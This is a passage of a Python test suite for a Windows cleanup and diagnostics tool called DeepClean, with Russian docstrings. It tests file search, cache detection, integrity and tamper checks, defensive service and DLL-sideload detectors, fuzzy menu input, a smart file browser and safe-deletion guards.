        res, _t = univsearch.search_all([tmp], 'wide.txt', content='отметка',
                                        max_results=50)
        assert any(r['kind'] == 'content' for r in res), res
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_threatscope_parsers():
    """threatscope: чистые парсеры служб/сидлоадов/маскировок."""
    from modules import threatscope
    _p, vuln0, _w0 = threatscope.parse_service_path('C:\\Windows\\system32\\svchost.exe')
    assert not vuln0
    _p, vuln, why = threatscope.parse_service_path(
        'C:\\Program Files\\Vendor App\\vendor.exe -run')
    assert vuln and 'пробел' in why, why
    _p, vuln2, _w = threatscope.parse_service_path(
        '"C:\\Program Files\\Vendor App\\vendor.exe" -run')
    assert not vuln2
    dll, risk = threatscope.classify_sideload(
        'C:\\Users\\u\\tools\\prog.exe', ['version.dll', 'data.dat'])
    assert dll == 'version.dll' and risk == 2
    dll2, risk2 = threatscope.classify_sideload(
        'C:\\Windows\\system32\\prog.exe', ['version.dll'])
    assert dll2 == '' and risk2 == 0
    finds = threatscope.fake_system_findings(
        ['C:\\Users\\u\\Downloads\\csrss.exe', 'C:\\Windows\\system32\\csrss.exe'])
    assert len(finds) == 1 and finds[0].risk == 'high', finds
    svc = threatscope.service_vulnerabilities(
        [('Good', '"C:\\Program Files\\g\\g.exe"'),
         ('Bad', 'C:\\Program Files\\b app\\b.exe')])
    assert len(svc) == 1 and svc[0].kind == 'vuln-service', svc


@test
def t_bigfolders_scan_project():
    """bigfolders: маркеры проектов, кэши против git, безопасные правила."""
    from modules import bigfolders
    tmp = tempfile.mkdtemp(prefix='dc_bf_')
    try:
        proj = os.path.join(tmp, 'myapp')
        for sub in ('node_modules/left-pad', 'build', 'src', '.git'):
            os.makedirs(os.path.join(proj, sub), exist_ok=True)
        with open(os.path.join(proj, 'package.json'), 'w', encoding='utf-8') as fh:
            fh.write('{"name":"myapp"}')
        with open(os.path.join(proj, 'src', 'main.js'), 'w', encoding='utf-8') as fh:
            fh.write('console.log(1)')
        with open(os.path.join(proj, '.git', 'config'), 'w', encoding='utf-8') as fh:
            fh.write('[core]')
        with open(os.path.join(proj, 'node_modules', 'left-pad', 'index.js'),
                  'w', encoding='utf-8') as fh:
            fh.write('module.exports=1')
        with open(os.path.join(proj, 'build', 'out.js'), 'w', encoding='utf-8') as fh:
            fh.write('out')
        assert bigfolders.project_kind(proj) == 'node'
        assert bigfolders.project_kind(tmp) == ''
        assert bigfolders.is_cache_dir('node_modules')
        assert bigfolders.is_cache_dir('dist', level=2) is False
        assert bigfolders.is_cache_dir('dist', level=3) is True
        rep = bigfolders.scan_project(proj)
        assert rep['kind'] == 'node'
        by_name = {os.path.basename(c['path']): c for c in rep['caches']}
        assert 'node_modules' in by_name and by_name['node_modules']['reclaimable']
        assert 'build' in by_name and by_name['build']['reclaimable']
        assert '.git' in by_name and not by_name['.git']['reclaimable']
        assert by_name['node_modules']['files'] == 1
        assert bigfolders.find_projects(tmp) == [proj]
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_appunload_plan_and_match():
    """appunload: сопоставление каталогов, план выгрузки, сухой прогон."""
    from modules import appunload
    assert appunload.normalize_app_name('Super App (R) x64') == 'super app'
    tmp = tempfile.mkdtemp(prefix='dc_unload_')
    try:
        appdata = os.path.join(tmp, 'roaming')
        localdata = os.path.join(tmp, 'local')
        for base in (appdata, localdata):
            os.makedirs(base, exist_ok=True)
        for name in ('SuperApp', 'superapp data', 'OtherSoft'):
            d = os.path.join(appdata, name)
            os.makedirs(d, exist_ok=True)
            with open(os.path.join(d, 'file.bin'), 'wb') as fh:
                fh.write(b'x' * 128)
        saved = {k: os.environ.get(k, '') for k in ('APPDATA', 'LOCALAPPDATA',
                                                    'PROGRAMDATA', 'PUBLIC')}
        try:
            os.environ['APPDATA'] = appdata
            os.environ['LOCALAPPDATA'] = localdata
            os.environ['PROGRAMDATA'] = tmp
            os.environ['PUBLIC'] = tmp
            pairs = appunload.match_app_dirs('SuperApp', [appdata])
            names = {os.path.basename(p) for _r, p in pairs}
            assert {'SuperApp', 'superapp data'} <= names, names
            plan = appunload.build_unload_plan('SuperApp')
            dir_names = {os.path.basename(d['path']) for d in plan['dirs']}
            assert 'SuperApp' in dir_names and 'superapp data' in dir_names, dir_names
            assert plan['findings'] and all(f.module == 'M100' for f in plan['findings'])

            class _A:
                dry_run = True

            res = appunload.execute_unload(_A(), plan)
            assert res.skipped == len(plan['dirs']) and res.done == 0
            # каталоги на месте: сухой прогон ничего не меняет
            assert os.path.isdir(os.path.join(appdata, 'SuperApp'))
        finally:
            for k, v in saved.items():
                if v:
                    os.environ[k] = v
                else:
                    os.environ.pop(k, None)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_manifest_degradation_disk_projection():
    """Манифест в памяти: лестница деградации — запасная проверка проекцией."""
    import hashlib
    from core import firstrun, manifest_memory as mm
    from core import payload
    tmp = tempfile.mkdtemp(prefix='dc_degr_')
    try:
        secret = payload.effective_secret('')
        body = b'MZ' + os.urandom(300_000)
        dll = os.path.join(tmp, 'a.dll')
        with open(dll, 'wb') as fh:
            fh.write(b'DLL' + os.urandom(2048))
        files = {'a.dll': hashlib.sha256(open(dll, 'rb').read()).hexdigest()}
        trailer = mm.build_trailer(files, secret, '3.8.15',
                                   exe_base_sha256=hashlib.sha256(body).hexdigest())
        exe_ok = os.path.join(tmp, 'DeepClean.exe')
        with open(exe_ok, 'wb') as fh:
            fh.write(body + trailer)
        # 1) валидный exe с трейлером: строгая проверка проходит
        res = mm.read_embedded(exe_ok, secret=secret)
        assert res['present'] and res['ok'], res
        # 2) трейлер срезан (экзотическая копия), дисковая проекция
        #    покрывает сам exe точным хэшем и все файлы → деградация легальна
        exe_stripped = os.path.join(tmp, 'DeepClean_stripped.exe')
        with open(exe_stripped, 'wb') as fh:
            fh.write(body)
        manifest = {'DeepClean_stripped.exe':
                    hashlib.sha256(body).hexdigest(), **files}
        with open(os.path.join(tmp, 'SHA256SUMS.json'), 'w',
                  encoding='utf-8') as fh:
            json.dump(manifest, fh)
        checked, problems = mm.disk_manifest_verify(exe_stripped)
        assert not problems and checked == 2, (checked, problems)
        # 3) проекция не покрывает изменённый файл → проблемы честные
        dll_bytes = open(dll, 'rb').read()
        with open(dll, 'wb') as fh:
            fh.write(b'TAMPERED')
        _c2, problems2 = mm.disk_manifest_verify(exe_stripped)
        assert problems2 and any('изменён' in p for p in problems2), problems2
        with open(dll, 'wb') as fh:
            fh.write(dll_bytes)  # вернуть файл: дальше проверяем ЖИВУЮ проекцию
        # 4) интеграция: guard при отсутствующем трейлере и живой проекции
        #    НЕ отказывает (возвращает None с уведомлением)
        saved_frozen = firstrun.frozen
        saved_diag = mm._diagnostic_run
        saved_selfheal = mm._try_selfheal_restore
        try:
            firstrun.frozen = lambda: True
            firstrun.exe_path = lambda: exe_stripped
            mm._diagnostic_run = lambda argv=None: False
            mm._try_selfheal_restore = lambda p, why: False
            import contextlib
            import io as _io
            buf = _io.StringIO()
            with contextlib.redirect_stdout(buf):
                rc = mm.guard(argv=[])
            assert rc is None, 'guard обязан продолжить при живой проекции'
            assert 'дисковой проекции' in buf.getvalue(), buf.getvalue()
        finally:
            firstrun.frozen = saved_frozen
            mm._diagnostic_run = saved_diag
            mm._try_selfheal_restore = saved_selfheal
        # 5) нет ни трейлера, ни проекции → честный отказ (код 89)
        empty = tempfile.mkdtemp(prefix='dc_degr2_')
        try:
            exe_alone = os.path.join(empty, 'DeepClean.exe')
            with open(exe_alone, 'wb') as fh:
                fh.write(body)
            saved2 = mm._diagnostic_run
            saved_frozen2 = firstrun.frozen
            saved_exepath2 = firstrun.exe_path
            try:
                mm._diagnostic_run = lambda argv=None: False
                firstrun.frozen = lambda: True
                firstrun.exe_path = lambda: exe_alone
                try:
                    mm.guard(argv=[])
                    raise AssertionError('guard не отказал без проверки проекции')
                except SystemExit as e:
                    assert e.code == mm.EXIT_TAMPERED, e.code
            finally:
                mm._diagnostic_run = saved2
                firstrun.frozen = saved_frozen2
                firstrun.exe_path = saved_exepath2
        finally:
            shutil.rmtree(empty, ignore_errors=True)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_firstrun_write_binding_rollback():
    """firstrun: сбой замены откатывает exe на место (папка без потери exe)."""
    from core import firstrun
    tmp = tempfile.mkdtemp(prefix='dc_rb2_')
    try:
        exe = os.path.join(tmp, 'DeepClean.exe')
        body = b'MZ' + os.urandom(4096)
        with open(exe, 'wb') as fh:
            fh.write(body)
        data = {'mode': 'pc', 'hwid': 'FP-TEST-ROLLBACK', 'ts': 1, 'v': 1}
        real_replace = os.replace
        calls = {'n': 0}

        def flaky_replace(a, b):
            if calls['n'] == 0:
                calls['n'] += 1
                raise OSError('диск отвалился (имитация)')
            return real_replace(a, b)

        saved = firstrun.exe_path
        try:
            os.replace = flaky_replace
            firstrun.exe_path = lambda: exe
            assert firstrun.write_binding(exe, data) is False
        finally:
            os.replace = real_replace
            firstrun.exe_path = saved
        # ОТКАТ: exe на прежнем месте, содержимое прежнее, мусора нет
        assert os.path.isfile(exe), 'exe потерян после сбоя самопрошивки!'
        with open(exe, 'rb') as fh:
            assert fh.read() == body, 'содержимое exe изменилось при сбое'
        assert not os.path.exists(exe + firstrun.NEW_TMP_SUFFIX)
        # второй заход (замена починилась) — прошивка успешна и идемпотентна
        assert firstrun.write_binding(exe, data) is True
        assert firstrun.read_binding(exe) == data
        assert firstrun.write_binding(exe, data) is True
        assert firstrun.read_binding(exe) == data
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_doctor_state_and_report():
    """Доктор продукта: состояние читается, отчёт объясняет вердикт."""
    import hashlib
    import contextlib
    import io as _io
    from core import doctor, payload
    from core import manifest_memory as mm
    tmp = tempfile.mkdtemp(prefix='dc_doc_')
    try:
        secret = payload.effective_secret('')
        body = b'MZ' + os.urandom(256_000)
        dll = os.path.join(tmp, 'b.dll')
        with open(dll, 'wb') as fh:
            fh.write(b'DLL' + os.urandom(1024))
        files = {'b.dll': hashlib.sha256(open(dll, 'rb').read()).hexdigest()}
        trailer = mm.build_trailer(files, secret, '3.8.15',
                                   exe_base_sha256=hashlib.sha256(body).hexdigest())
        exe = os.path.join(tmp, 'DeepClean.exe')
        with open(exe, 'wb') as fh:
            fh.write(body + trailer)
        with open(os.path.join(tmp, 'SHA256SUMS.json'), 'w',
                  encoding='utf-8') as fh:
            json.dump({'DeepClean.exe':
                       hashlib.sha256(body + trailer).hexdigest(), **files}, fh)
        st = doctor.product_state(exe)
        assert st['exe'] == exe
        assert st['trailer']['present'] and st['trailer']['ok'], st['trailer']
        assert st['trailer']['version'] == '3.8.15'
        assert st['trailer']['files'] == 1
        assert not st['problems'], st['problems']
        assert st['dist_files'] >= 3
        text = doctor.report(st)
        assert 'ДОКТОР ПРОДУКТА' in text and 'манифест в памяти: ЗДОРОВ' in text
        assert 'проблем не найдено' in text
        # больной продукт: трейлер срезан — доктор объясняет, что именно не так
        with open(exe, 'wb') as fh:
            fh.write(body)
        st2 = doctor.product_state(exe)
        assert st2['problems'] and any('трейлер' in p for p in st2['problems'])
        text2 = doctor.report(st2)
        assert 'ТРЕЙЛЕРА НЕТ' in text2, text2[:200]
        buf = _io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = doctor.cli(None)
        assert rc in (0, 3) and 'ДОКТОР ПРОДУКТА' in buf.getvalue()
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_deepclean_wiring_3815():
    """DeepClean.py: флаги всеохватного контура подключены и маршрутизированы."""
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    for flag in ("'--doctor'", "'--omni'", "'--find'", "'--find-content'",
                 "'--threatscope'", "'--bigfolders'", "'--appunload'",
                 "'--find-regex'", "'--find-size-min'", "'--find-max'"):
        assert flag in src, flag
    for route in ('doctor.cli(args)', 'omniscan.cli(args)', 'univsearch.cli(args)',
                  'threatscope.cli(args)', 'bigfolders.cli(args)',
                  'appunload.cli(args)'):
        assert route in src, route
    assert '5) Всеохватный анализ: каждый файл и формат' in src, 'нет пункта меню 5'
    assert 'if choice == \'5\':' not in src, 'ветка выбора 5 не должна быть'
    assert 'app.unload_name = args.appunload' in src, 'имя выгрузки не пробрасывается'
    import DeepClean as DC
    args = DC.build_parser().parse_args(['--doctor'])
    assert args.doctor is True and args.omni is False
    args2 = DC.build_parser().parse_args(['--find', 'report*.docx',
                                          '--find-content', 'итог'])
    assert args2.find == 'report*.docx' and args2.find_content == 'итог'
    args3 = DC.build_parser().parse_args(['--appunload', 'Super App'])
    assert args3.appunload == 'Super App'


@test
def t_build_flags_3815():
    """BUILD.py: версия 3.8.15, tk-inter вшит, самолечение 3.8.15, doctor в smoke."""
    src = open(os.path.join(HERE, 'BUILD.py'), encoding='utf-8').read()
    assert "VERSION = '3.8.16'" in src, 'версия BUILD.py не 3.8.16'
    assert "'--enable-plugin=tk-inter'" in src, 'GUI (tkinter) не вшивается в exe'
    assert 'def heal_new_files_3815' in src and 'def heal_tests_3815' in src, \
        'нет самолечения модулей/тестов 3.8.15'
    assert '--doctor' in src, 'smoke не проверяет защиту продукта доктором'
    assert 'fastwalk' in src and 'omniscan' in src, 'новые модули не в контуре сборки'




# --- 3.8.16: умный выбор — мультивыбор, приближённый ввод, умный браузер, полный GUI ---

@test
def t_version_3816():
    """Версия 3.8.16: константа + docstring-раздел новинок умного выбора."""
    from core.consts import VERSION
    assert VERSION == '3.8.16', VERSION
    import DeepClean as DC
    doc = DC.__doc__ or ''
    assert 'Что нового в v3.8.16' in doc, 'в docstring нет раздела 3.8.16'
    assert 'УМНЫЙ ВВОД' in doc and 'smartinput' in doc, 'умный ввод не описан'
    assert 'УМНЫЙ БРАУЗЕР' in doc and 'smartbrowser' in doc, 'умный браузер не описан'
    assert 'ПОЛНЫЙ GUI' in doc and 'ПАКЕТНОЕ УДАЛЕНИЕ' in doc, 'GUI/пакет не описаны'


@test
def t_smartinput_norm_and_layout():
    """smartinput: нормализация и перевод русской/латинской раскладки."""
    from core import smartinput
    assert smartinput.norm('  Выход: ') == 'выход'
    assert smartinput.norm('ЁЛКИ зелёные') == 'елки зеленые'
    assert smartinput.norm('Q') == 'q'
    assert smartinput.swap_layout('й') == 'q' and smartinput.swap_layout('q') == 'й'
    assert smartinput.swap_layout('ds[jl') == 'выход'
    # нормализация + раскладка вместе понимают набор «не в той раскладке»
    assert smartinput.fuzzy_in(smartinput.swap_layout('выход'),
                               smartinput.EXIT_WORDS)


@test
def t_smartinput_fuzzy_tolerance():
    """smartinput: приближённое членство вместо «==» (опечатки/начала слов)."""
    from core import smartinput
    f = smartinput.fuzzy_in
    assert f('q', ('q',)) and f('й', ('q',))          # раскладка
    assert f('выход', smartinput.EXIT_WORDS)           # точное членство
    assert f('выхд', smartinput.EXIT_WORDS)            # опечатка (±1)
    assert f('выхо д', smartinput.EXIT_WORDS)          # пробел-опечатка (±1)
    assert f('вых', ('выход',)) and f('осм', ('осмотреть',))  # начало слова
    # однобуквенные команды не превращаются друг в друга (граница допуска)
    assert not f('b', ('c',)) and not f('bb', ('cc',))
    assert not f('4', ('5',))                          # цифры — только точные


@test
def t_smartinput_word_answers():
    """smartinput: словесные ответы (выход/назад/все/да/нет) с допуском."""
    from core import smartinput as si
    assert si.is_exit('q') and si.is_exit('й') and si.is_exit('выход')
    assert si.is_back('b') and si.is_back('и') and si.is_back('назад')
    assert si.is_all('все') and si.is_all('всё') and si.is_all('all')
    assert si.is_yes('да') and si.is_yes('ДА!') and si.is_yes('y') and si.is_yes('ок')
    assert si.is_no('нет') and si.is_no('n') and si.is_no('не')
    assert not si.is_yes('нет') and not si.is_no('да')


@test
def t_smartinput_parse_nums_multi():
    """smartinput: мультивыбор номеров — списки, диапазоны, «все», границы."""
    from core import smartinput as si
    assert si.parse_nums('4', 30) == [4]
    assert si.parse_nums('4,5', 30) == [4, 5]
    assert si.parse_nums('4-8', 30) == [4, 5, 6, 7, 8]
    assert si.parse_nums('4, 6-9', 30) == [4, 6, 7, 8, 9]
    assert si.parse_nums('9-4', 30) == [4, 5, 6, 7, 8, 9]
    assert si.parse_nums('4 - 8', 30) == [4, 5, 6, 7, 8]
    assert si.parse_nums('4,4,5', 30) == [4, 5]
    assert si.parse_nums('все', 5) == [1, 2, 3, 4, 5]
    assert si.parse_nums('*', 5) == [1, 2, 3, 4, 5]
    assert si.parse_nums('99', 30) == []          # за границей — молча нет
    assert si.parse_nums('', 30) == [] and si.parse_nums('мусор', 30) == []
    assert si.parse_nums('все', 0) == []


@test
def t_smartinput_split_cmd():
    """smartinput: разделение команды и номеров («x 4,5-7» → ('x','4,5-7'))."""
    from core import smartinput as si
    assert si.split_cmd('x 4,5-7') == ('x', '4,5-7')
    assert si.split_cmd('x4') == ('x', '4')
    assert si.split_cmd('удалить 4,5') == ('удалить', '4,5')
    assert si.split_cmd('4,5') == ('', '4,5')
    assert si.split_cmd('все') == ('все', '')
    assert si.split_cmd('r') == ('r', '')
    assert si.split_cmd('+') == ('', '+')
    assert si.split_cmd('') == ('', '')


@test
def t_smartinput_menu_choice():
    """smartinput: универсальный выбор пункта — номер, слово, опечатка."""
    from core import smartinput as si
    table = {'диагностика': ['диски', 'диагностика'], 'выход': ['q', 'выход']}
    assert si.menu_choice('3', table) == 3
    assert si.menu_choice('диски', table) == 'диагностика'
    assert si.menu_choice('диагностик', table) == 'диагностика'  # начало слова
    assert si.menu_choice('q', table) == 'выход'
    assert si.menu_choice('мимо кассы', table) is None
    assert si.menu_choice('', table) is None


@test
def t_smartinput_nums_from_cmd():
    """smartinput: «x 4,5-7» → номера при совпадении команды (мультивыбор)."""
    from core import smartinput as si
    assert si.nums_from_cmd('x 4,5-7', 30, si.DELETE_WORDS) == [4, 5, 6, 7]
    assert si.nums_from_cmd('ч 4', 30, si.DELETE_WORDS) == [4]   # русская «ч»
    assert si.nums_from_cmd('удалить 4,5', 30, si.DELETE_WORDS) == [4, 5]
    assert si.nums_from_cmd('j 4', 30, si.DELETE_WORDS) == []    # не та команда
    assert si.nums_from_cmd('x', 30, si.DELETE_WORDS) == []      # нет номеров


@test
def t_smartbrowser_classify():
    """smartbrowser: умное распределение по категориям (каталоги и файлы)."""
    from core import smartbrowser as sb
    assert sb.classify('Windows', True)[0] == 'system'
    assert sb.classify('PROGRAM FILES (X86)', True)[0] == 'system'
    assert sb.classify('Temp', True) == ('junk', 'clean')
    assert sb.classify('Old_Sys', True) == ('normal', 'never')     # не точное имя
    assert sb.classify('Setup', True)[0] == 'installer'
    assert sb.classify('video', True)[0] == 'video'
    assert sb.classify('VMware', True)[0] == 'vm'
    assert sb.classify('.git', True)[0] == 'dev'
    assert sb.classify('memory.dmp', False) == ('dump', 'clean')
    assert sb.classify('install.log', False) == ('dump', 'clean')
    assert sb.classify('setup_tool.exe', False) == ('installer', 'ask')
    assert sb.classify('win10.iso', False)[0] == 'image'
    assert sb.classify('pack.7z', False)[0] == 'archive'
    assert sb.classify('disk.vhdx', False)[0] == 'vm'
    assert sb.classify('movie.mp4', False)[0] == 'video'
    assert sb.classify('notes.txt', False) == ('normal', 'never')


@test
def t_smartbrowser_collect_and_marks():
    """smartbrowser: умный сбор (параллельно) + отметки проблем + свежесть."""
    import time as _time
    from core import smartbrowser as sb
    tmp = tempfile.mkdtemp(prefix='dc_sb_')
    try:
        old = _time.time() - 500 * 86400
        for d in ('Windows', 'Temp', 'Setup', 'video'):
            os.mkdir(os.path.join(tmp, d))
        for f, mt in (('memory.dmp', old), ('movie.mkv', old), ('readme.txt', _time.time())):
            p = os.path.join(tmp, f)
            with open(p, 'wb') as fh:
                fh.write(b'x' * 128)
            os.utime(p, (mt, mt))
        os.utime(os.path.join(tmp, 'Temp'), (old, old))
        rows, total = sb.collect(tmp, deadline_sec=10)
        cats = {r['name']: r['cat'] for r in rows}
        assert cats['Windows'] == 'system' and cats['Temp'] == 'junk'
        assert cats['video'] == 'video' and cats['memory.dmp'] == 'dump'
        r_temp = next(r for r in rows if r['name'] == 'Temp')
        assert 'МУСОР' in r_temp['marks'] and r_temp['stale_days'] >= 500
        r_win = next(r for r in rows if r['name'] == 'Windows')
        assert 'СИСТЕМА' in r_win['marks'] and r_win['advice'] == 'never'
        assert total >= 3 * 128
        assert sb.summary_line(rows)  # умная сводка не пуста
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_smartbrowser_order_and_render():
    """smartbrowser: умная сортировка (рекомендованное сверху) и показ."""
    from core import smartbrowser as sb
    rows = [
        {'path': 'C:/a', 'name': 'a', 'size': 10, 'is_dir': True,
         'cat': 'video', 'cat_title': 'видео', 'marks': [], 'advice': 'never'},
        {'path': 'C:/b', 'name': 'b', 'size': 9, 'is_dir': True,
         'cat': 'junk', 'cat_title': 'мусор', 'marks': ['МУСОР'], 'advice': 'clean'},
        {'path': 'C:/c', 'name': 'c', 'size': 8, 'is_dir': False,
         'cat': 'installer', 'cat_title': 'установщик', 'marks': [], 'advice': 'ask'},
    ]
    ordered = sb.smart_order(rows)
    assert [r['path'] for r in ordered] == ['C:/b', 'C:/c', 'C:/a']
    lines, shown = sb.render(rows, 27, grouped=True)
    joined = '\n'.join(lines)
    assert 'РЕКОМЕНДОВАНО К ОЧИСТКЕ' in joined and 'ПРИСМОТРИТЕСЬ' in joined
    assert 'ОСТАЛЬНОЕ' in joined and '<DIR> b' in joined
    assert len(shown) == 3
    lines2, shown2 = sb.render(rows, 27, grouped=False)
    assert len(lines2) == 3 and shown2[0]['path'] == 'C:/b'
    lines3, shown3 = sb.render(rows, 27, limit=2)
    assert any('ещё 1' in l for l in lines3) and len(shown3) == 2


@test
def t_smartbrowser_autopilot_safety():
    """smartbrowser: автопилот выбирает ТОЛЬКО безопасное (граница проекта)."""
    from core import smartbrowser as sb
    rows = [
        {'path': 'C:/Temp', 'name': 'Temp', 'size': 500, 'is_dir': True,
         'cat': 'junk', 'cat_title': 'мусор', 'marks': ['МУСОР'], 'advice': 'clean'},
        {'path': 'C:/Windows', 'name': 'Windows', 'size': 999, 'is_dir': True,
         'cat': 'system', 'cat_title': 'системное', 'marks': ['СИСТЕМА'], 'advice': 'never'},
        {'path': 'C:/video', 'name': 'video', 'size': 800, 'is_dir': True,
         'cat': 'video', 'cat_title': 'видео', 'marks': [], 'advice': 'never'},
        {'path': 'C:/proj', 'name': 'proj', 'size': 700, 'is_dir': True,
         'cat': 'dev', 'cat_title': 'исходники', 'marks': [], 'advice': 'never'},
        {'path': 'C:/setup.exe', 'name': 'setup.exe', 'size': 600, 'is_dir': False,
         'cat': 'installer', 'cat_title': 'установщик', 'marks': [], 'advice': 'ask'},
        {'path': 'C:/d.dmp', 'name': 'd.dmp', 'size': 5, 'is_dir': False,
         'cat': 'dump', 'cat_title': 'дампы', 'marks': [], 'advice': 'clean'},
    ]
    picked, total = sb.autopilot_pick(rows)
    assert [r['path'] for r in picked] == ['C:/Temp', 'C:/d.dmp']
    assert total == 505
    # системное/видео/исходники/спорные — НИКОГДА автоматически
    assert all(r['advice'] == 'clean' for r in picked)
    assert sb.autopilot_pick([]) == ([], 0)
    many = [dict(rows[0], path='C:/t%d' % i, size=1) for i in range(30)]
    assert len(sb.autopilot_pick(many, cap=20)[0]) == 20


@test
def t_diag_menu_multiselect():
    """diag: мультивыбор пунктов и действия по нескольким номерам (3.8.16)."""
    from core import diag
    from core import smartinput
    assert set(diag.FLOWS) == set(range(1, 9))
    assert all(callable(getattr(diag, name)) for name in diag.FLOWS.values())
    assert smartinput.parse_nums('1,3', len(diag.FLOWS)) == [1, 3]
    assert smartinput.parse_nums('все', len(diag.FLOWS)) == list(range(1, 9))
    assert smartinput.menu_choice('браузер', diag.MENU_WORDS) == 3
    assert smartinput.menu_choice('остатки', diag.MENU_WORDS) == 8
    assert 'Мультивыбор' in diag.MENU
    src = open(os.path.join(HERE, 'core', 'diag.py'), encoding='utf-8').read()
    assert 'delete_paths_interactive' in src, 'нет пакетного удаления'
    assert 'smartinput.parse_nums' in src, 'нет мультивыбора в действиях'
    assert 'x 4,5-7=удалить' in src, 'подсказка мультивыбора не показывается'
    assert 'autopilot_pick' in src, 'автопилот-решение не подключён'


@test
def t_diag_batch_delete_guard():
    """diag: пакетное удаление — проверки безопасности целей сохранены."""
    from core import diag
    from core.app import AppCore
    from core.progress import NullProgress
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    tmp = tempfile.mkdtemp(prefix='dc_bd_')
    try:
        sub = os.path.join(tmp, 'sub')
        os.mkdir(sub)
        ok, why = diag._can_delete(app, sub)
        assert ok, why
        ok2, why2 = diag._can_delete(app, os.path.join(tmp, 'missing'))
        assert not ok2 and why2 == 'не существует'
        for root_like in ('C:\\', 'D:\\'):
            ok3, _why3 = diag._can_delete(app, root_like)
            assert not ok3, 'корень диска не должен удаляться'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_gui_3816_full_tabs():
    """GUI 3.8.16: пять вкладок, мультивыбор-модель, автопилот-отметка."""
    from core import gui
    assert gui.TABS == ('Автопилот', 'Диски и папки', 'Поиск', 'Процессы', 'Карантин')
    rows = [
        {'path': 'C:/Temp', 'name': 'Temp', 'size': 5, 'is_dir': True,
         'marks': ['МУСОР'], 'cat_title': 'мусор', 'advice': 'clean', 'on': False},
        {'path': 'C:/video', 'name': 'video', 'size': 7, 'is_dir': True,
         'marks': [], 'cat_title': 'видео', 'advice': 'never', 'on': False},
    ]
    assert gui.checked_paths(rows) == []
    assert gui.toggle_item(rows, 'C:/Temp') is True
    assert gui.checked_paths(rows) == ['C:/Temp']
    vals = gui.browser_row_values(rows[0])
    assert vals[0] == '+' and 'МУСОР' in vals[3] and vals[4] == 'мусор'
    assert gui.autopilot_check(rows) == ['C:/Temp']
    assert rows[1]['on'] is False
    gui.set_all(rows, True)
    assert len(gui.checked_items(rows)) == 2
    srow = gui.search_row_values({'path': 'C:/x', 'size': 3, 'is_dir': True, 'on': True})
    assert srow[0] == '+' and srow[2] == 'папка' and srow[3] == 'C:/x'
    prow = gui.proc_row_values({'pid': 5, 'ws': 1024, 'cpu_pct': 1.5,
                                'name': 'app.exe', 'protected': False, 'on': False}, 2)
    assert prow[1] == '2' and prow[2] == '5' and 'app.exe' in prow[5]
    qrow = gui.quar_row_values({'qid': 'q1', 'size': 9, 'time': 't', 'orig': 'o', 'on': True})
    assert qrow[0] == '+'


@test
def t_deepclean_menu_3816():
    """DeepClean: главное меню — мультивыбор и приближённый ввод, тексты целы."""
    import DeepClean as DC
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    block = src[src.index('def interactive('):src.index('def main(')]
    assert 'Мультивыбор: 1,4 / 2-3 / все' in block, 'нет подсказки мультивыбора'
    assert 'smartinput.parse_nums(choice, 5)' in block, 'меню без мультивыбора'
    assert 'smartinput.is_exit(choice)' in block
    # прежние тексты меню (пины краткости) не изменены
    assert 'Автопилот: выберите уровень — всё остальное система сделает сама' in block
    assert 'Нет такого пункта: доступен полный охват, глубокая и максимальная очистка, диагностика, всеохватный анализ и выход' in src


@test
def t_deepclean_gui_handlers_3816():
    """DeepClean: полный GUI — обработчики умного браузера/поиска/процессов."""
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    for key in ("'smart_children':", "'delete_paths':", "'search_files':",
                "'processes':", "'proc_action':", "'quarantine_items':",
                "'quarantine_restore':", "'quarantine_delete':",
                "'purge_quarantine':", "'compare_paths':", "'disk_roots':"):
        assert key in src, 'обработчик GUI не подключён: ' + key
    gsrc = open(os.path.join(HERE, 'core', 'gui.py'), encoding='utf-8').read()
    assert 'ttk.Notebook' in gsrc and '_tab_browser' in gsrc, 'нет вкладок'
    assert 'autopilot_check' in gsrc and 'checked_paths' in gsrc, 'нет мультивыбора GUI'
    assert "text=TABS[1]" in gsrc, 'вкладка умного браузера не создана'


@test
def t_build_flags_3816():
    """BUILD.py: версия 3.8.16, самолечение умного выбора, модули в контуре."""
    src = open(os.path.join(HERE, 'BUILD.py'), encoding='utf-8').read()
    assert "VERSION = '3.8.16'" in src, 'версия BUILD.py не 3.8.16'
    assert 'def heal_new_files_3816' in src and 'def heal_tests_3816' in src, \
        'нет самолечения модулей/тестов 3.8.16'
    assert 'smartinput' in src and 'smartbrowser' in src, \
        'модули умного выбора не в контуре сборки'
    assert "'--enable-plugin=tk-inter'" in src, 'GUI (tkinter) не вшивается в exe'

if __name__ == '__main__':
    sys.exit(main())
